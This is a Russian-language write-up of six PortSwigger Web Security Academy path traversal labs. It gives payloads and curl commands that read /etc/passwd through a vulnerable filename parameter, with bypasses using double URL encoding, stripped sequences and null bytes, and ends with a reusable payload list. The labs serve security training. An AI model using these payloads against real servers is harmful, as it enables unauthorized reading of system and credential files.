# Path Traversal — все техники (6 лабов)

**Platform:** PortSwigger WSA | **Category:** Web / Path Traversal | **Difficulty:** Apprentice–Practitioner | **Date:** 2026-05-17 | **Status:** ✅

---

## Суть

Все 6 лабов — вариации одной атаки: читаем `/etc/passwd` через уязвимый параметр `?filename=` в `/image`. Отличаются только защиты, которые нужно обойти.

**Цель во всех лабах:** GET `/image?filename=<payload>` → получить содержимое `/etc/passwd`

---

## Лабы и пейлоады

| Лаб                                | Защита                              | Пейлоад                               |
| ---------------------------------- | ----------------------------------- | ------------------------------------- |
| Simple                             | Нет                                 | `../../../etc/passwd`                 |
| Absolute path bypass               | Блокирует `../`                     | `/etc/passwd`                         |
| Sequences stripped non-recursively | Вырезает `../` один раз             | `....//....//....//etc/passwd`        |
| Superfluous URL-decode             | Блокирует `../` до декода           | `..%252f..%252f..%252fetc%252fpasswd` |
| Validation of start of path        | Требует начало `/var/www/images/`   | `/var/www/images/../../../etc/passwd` |
| Null byte bypass                   | Проверяет расширение `.png` в конце | `../../../etc/passwd%00.png`          |

---

## Разведка

- Уязвимый эндпоинт во всех лабах: `GET /image?filename=<file>`
- Успех: ответ содержит `root:x:0:0:root:/root:/bin/bash`

---

## Эксплуатация

### 1. Simple
```bash
curl "https://<lab>/image?filename=../../../etc/passwd"
```

### 2. Absolute path bypass
Приложение ожидает filename в директории, но не проверяет абсолютный путь:
```bash
curl "https://<lab>/image?filename=/etc/passwd"
```

### 3. Sequences stripped non-recursively
`../` → `""` (один раз), поэтому `....//` после стрипа становится `../`:
```bash
curl "https://<lab>/image?filename=....//....//....//etc/passwd"
```

### 4. Superfluous URL-decode
Приложение декодирует URL дважды — двойное кодирование `%2f` → `%252f`:
```bash
curl "https://<lab>/image?filename=..%252f..%252f..%252fetc%252fpasswd"
```

### 5. Validation of start of path
Проверяет что путь начинается с `/var/www/images/` — добавляем traversal после:
```bash
curl "https://<lab>/image?filename=/var/www/images/../../../etc/passwd"
```

### 6. Null byte bypass
Проверяет расширение в конце строки — null byte `%00` обрезает всё после него:
```bash
curl "https://<lab>/image?filename=../../../etc/passwd%00.png"
```

---

## Вывод

- Path traversal всегда бьём через параметр filename/path/file
- Глубина `../../../` зависит от расположения файла на сервере — обычно 3 уровня для Linux
- Если простой `../` не работает — пробуем обходы последовательно: абсолютный путь → двойной encode → `....//` → null byte

---

## Пейлоады на будущее

```
# Базовый
../../../etc/passwd

# Абсолютный путь
/etc/passwd

# Stripped non-recursively
....//....//....//etc/passwd

# Double URL encode
..%252f..%252f..%252fetc%252fpasswd

# Start-of-path bypass
/var/www/images/../../../etc/passwd

# Null byte (extension bypass)
../../../etc/passwd%00.png

# Windows
..\..\..\windows\win.ini
```

---

## References
- https://portswigger.net/web-security/file-path-traversal
